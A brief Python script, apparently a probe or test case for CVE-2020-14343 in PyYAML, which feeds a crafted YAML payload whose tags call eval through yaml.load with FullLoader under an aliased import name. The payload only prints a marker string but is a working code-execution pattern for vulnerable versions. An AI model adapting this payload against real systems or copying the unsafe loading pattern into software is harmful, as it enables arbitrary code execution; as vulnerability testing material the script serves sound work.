from yaml import load as imported_loader
import yaml

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

selected_loader = imported_loader

print("CASE: alias_imported_symbol_vulnerable")
print("PyYAML:", yaml.__version__)
result = selected_loader(payload, Loader=yaml.FullLoader)
print("RUNTIME_REACHED: imported callable alias -> yaml.load")
